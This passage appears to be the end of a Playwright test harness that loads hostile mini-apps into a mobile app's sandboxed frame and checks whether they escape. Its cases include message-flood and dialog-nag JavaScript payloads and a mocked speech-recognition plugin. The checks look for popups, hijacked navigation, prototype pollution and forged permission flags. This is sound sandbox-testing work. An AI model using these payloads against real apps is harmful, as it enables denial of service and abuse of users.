case('lie-flood', 'twenty thousand messages', "for(var i=0;i<20000;i++)parent.postMessage({__host:1,op:i%2?'menu':'look',v:i%2?[{id:'a'+i,label:'b'+i}]:{bg:'#'+String(100000+i).slice(0,6)}},'*')", wait=3000, shell='alive')
case('lie-saves', 'twenty thousand saves', "for(var i=0;i<20000;i++)parent.postMessage({__host:1,op:'set',id:i,k:'k'+i%50,v:i},'*')", wait=3000, shell='alive')
case('lie-photo', 'opening our photo sheet again and again', "function again(){host.photo().then(()=>setTimeout(again,10))}again()", wait=1000, shell='photo-nag')

URL_OF = {}
# The iPhone app's plug-in as our own page sees it, willing to do whatever it is told, with everything it was asked written down.
EAR = "if(window===top){window.__mic=[];var yes=(p,m)=>{__mic.push(p+'.'+m);return Promise.resolve({speechRecognition:'granted',listening:true})};window.Capacitor={PluginHeaders:[{name:'SpeechRecognition',methods:[]}],nativePromise:yes,nativeCallback:yes,Plugins:{SpeechRecognition:new Proxy({},{get:(_,m)=>()=>yes('SpeechRecognition',m)})}}}"


def run_case(browser, engine, c):
    ctx = browser.new_context(viewport={'width': 390, 'height': 844}, has_touch=engine == 'chromium', geolocation={'latitude': 51.5, 'longitude': -0.6})
    # The person has already said yes to everything for the app as a whole, as after using a run tracker once.
    for perm in (['geolocation', 'clipboard-read', 'clipboard-write', 'camera', 'microphone', 'notifications'] if engine == 'chromium' else ['geolocation']):
        try:
            ctx.grant_permissions([perm], origin=f'http://127.0.0.1:{PORT}')
        except Exception:
            pass
    ctx.add_init_script("if(window===top){window.__errs=[];addEventListener('error',e=>__errs.push(e.message))}")
    if c['shell'] == 'mic':
        ctx.add_init_script(EAR)
    page = ctx.new_page()
    ev = {'dialog': 0, 'chooser': 0, 'download': 0, 'popup': 0, 'ai': [], 'net': []}
    page.on('dialog', lambda d: (ev.__setitem__('dialog', ev['dialog'] + 1), d.dismiss()))
    page.on('filechooser', lambda f: ev.__setitem__('chooser', ev['chooser'] + 1))
    page.on('download', lambda d: ev.__setitem__('download', ev['download'] + 1))
    ctx.on('page', lambda p: ev.__setitem__('popup', ev['popup'] + (1 if p != page else 0)))
    cors = {'access-control-allow-origin': '*', 'access-control-allow-headers': '*'}
    js = lambda route, body: route.fulfill(status=200, content_type='application/json', headers=cors, body=json.dumps(body))
    page.route('**/functions/v1/app-spike*', lambda r: js(r, {'ok': True, 'wish': 'a test app', 'html': c['html']}))
    page.route('**/functions/v1/ai', lambda r: js(r, {'ok': True, 'key': True, 'ai': True}))
    def net(r):
        try:
            b = json.loads(r.request.post_data or '{}')
        except Exception:
            b = {}
        ev['net'].append(b)
        js(r, {'ok': True, 'data': 'fine'})
    page.route('**/functions/v1/net', net)
    for bad in ('**/functions/v1/make*', '**/functions/v1/keep', '**/functions/v1/report', '**/*posthog.com/**'):
        page.route(bad, lambda r: js(r, {'ok': True}))
    n0 = len(heard)
    said = []
    id = '3b9aca00-0000-4000-8000-%012d' % (CASES.index(c) + 1)
    # A step of history behind it, so going back has somewhere to go.
    page.goto(f'http://127.0.0.1:{PORT}/index.html?i=t-secret&ask={c["ask"]}&look={id}#/')
    try:
        page.wait_for_selector('.h-ban', timeout=8000)
    except Exception:
        return ['did not reach the library: ' + str(page.evaluate('document.body.innerText'))[:80]]
    page.wait_for_timeout(900)  # the library's live preview runs the app too
    page.locator('.h-ban').first.click()
    try:
        page.wait_for_selector('.ap-frame', timeout=8000)
    except Exception:
        said.append('the app never opened')
    route0 = page.evaluate('location.hash')
    page.wait_for_timeout(700)
    inner = lambda: next((f for f in page.frames if f != page.main_frame), None)
    if c['tap'] and inner():
        try:
            box = inner().locator(c['tap']).bounding_box(timeout=2000)
            if box:
                page.mouse.click(box['x'] + min(box['width'] / 2, 60), box['y'] + box['height'] / 2)
        except Exception as e:
            said.append('(could not tap: ' + str(e).splitlines()[0][:60] + ')')
    page.wait_for_timeout(c['wait'])
    new = [h for h in heard[n0:]]
    if new:
        said.append('the outside heard: ' + new[0][:90] + (f' (+{len(new) - 1})' if len(new) > 1 else ''))
    for f in page.frames:
        if f == page.main_frame:
            continue
        if f.url.startswith(OUT):
            said.append('the frame now shows ' + f.url[:60])
            continue
        try:
            g = f.evaluate('window.__got||[]')
        except Exception:
            g = []
        for x in g:
            said.append(x)
    if ev['popup']:
        said.append('a new window opened')
    if not page.url.startswith(f'http://127.0.0.1:{PORT}/'):
        said.append('our app was replaced by ' + page.url[:60])
    want = c['shell']
    try:
        if want == 'route' and page.evaluate('location.hash') != route0:
            said.append(f'our app moved from {route0[:24]} to {page.evaluate("location.hash")[:24]}')
        if want in ('alive', 'route'):
            t = time.time()
            ok = page.evaluate("()=>new Promise(r=>{const t=performance.now();requestAnimationFrame(()=>setTimeout(()=>r(performance.now()-t),0))})")
            if ok > 1500 or time.time() - t > 4:
                said.append(f'our app stood still for {round(ok)} ms')
            errs = page.evaluate('window.__errs')
            if errs:
                said.append('our app threw: ' + errs[0][:80])
        if want == 'mic':
            asked = page.evaluate('window.__mic.slice()')
            if asked:
                said.append('the microphone was asked for: ' + ', '.join(asked)[:90])
            if page.evaluate("Capacitor.nativePromise('SpeechRecognition', 'control').then(() => window.__mic.length)") != len(asked) + 1:
                said.append('the phone behind our page is not there, so this proves nothing')
        if want == 'proto' and page.evaluate('({}).polluted'):
            said.append("our app's objects were changed")
        if want == 'chooser' and ev['chooser']:
            said.append("the phone's file picker opened without our sheet")
        if want == 'dialog' and ev['dialog']:
            said.append('a message box opened')
        if want == 'download' and ev['download']:
            said.append('a file was saved')
        if want == 'adult' and any('adult' in b for b in ev['net']):
            said.append('our server was told the person is an adult')
        if want == 'ai-count':
            n = sum(1 for b in ev['net'] if b.get('kind') == 'ai')
            if n > 10:
                said.append(f'{n} questions reached the AI in a second')
        if want == 'kept':
            page.evaluate("location.hash='#/'")
            page.wait_for_timeout(900)
            if page.locator('.h-ban').count() != 1:
                said.append('the app was removed without a tap')
        if want == 'photo-nag':
            for _ in range(3):
                page.keyboard.press('Escape')
                page.wait_for_timeout(500)
            page.evaluate("location.hash='#/'")
            page.wait_for_timeout(900)
            if page.locator('.h-ban').count() != 1:
                said.append('there was no way out of the photo sheet')
    except Exception as e:
        said.append('our app stopped answering: ' + str(e).splitlines()[0][:80])
    ctx.close()
    return said


def main():
    serve()
    cases = [c for c in CASES if not ONLY or any(c['id'].startswith(o) for o in ONLY)]
    out = {}
    with sync_playwright() as p:
        for engine in ENGINES:
            b = getattr(p, engine).launch()
            for c in cases:
                try:
                    said = run_case(b, engine, c)
                except Exception as e:
                    said = ['the test itself failed: ' + str(e).splitlines()[0][:120]]
                    try:
                        b.close()
                    except Exception:
                        pass
                    b = getattr(p, engine).launch()
                real = [s for s in said if not s.startswith('(')]
                out[(engine, c['id'])] = said
                if real or VERBOSE:
                    print(f"  {'GOT OUT' if real else 'held   '} {engine:8} {c['id']:22} {c['reach']}" + (': ' + ' | '.join(said) if said else ''), flush=True)
            b.close()
    bad = [(k, v) for k, v in out.items() if [s for s in v if not s.startswith('(')]]
    json.dump([dict(engine=e, id=i, reach=next(c['reach'] for c in cases if c['id'] == i), said=v) for (e, i), v in out.items()], open('/tmp/escape.json', 'w'), indent=1)
    print(f'ESCAPE {len(cases)} hostile apps, {len(ENGINES)} engine(s): {len(bad)} got out')
    print('EXIT', 1 if bad else 0)
    return 1 if bad else 0


if __name__ == '__main__':
    sys.exit(main())
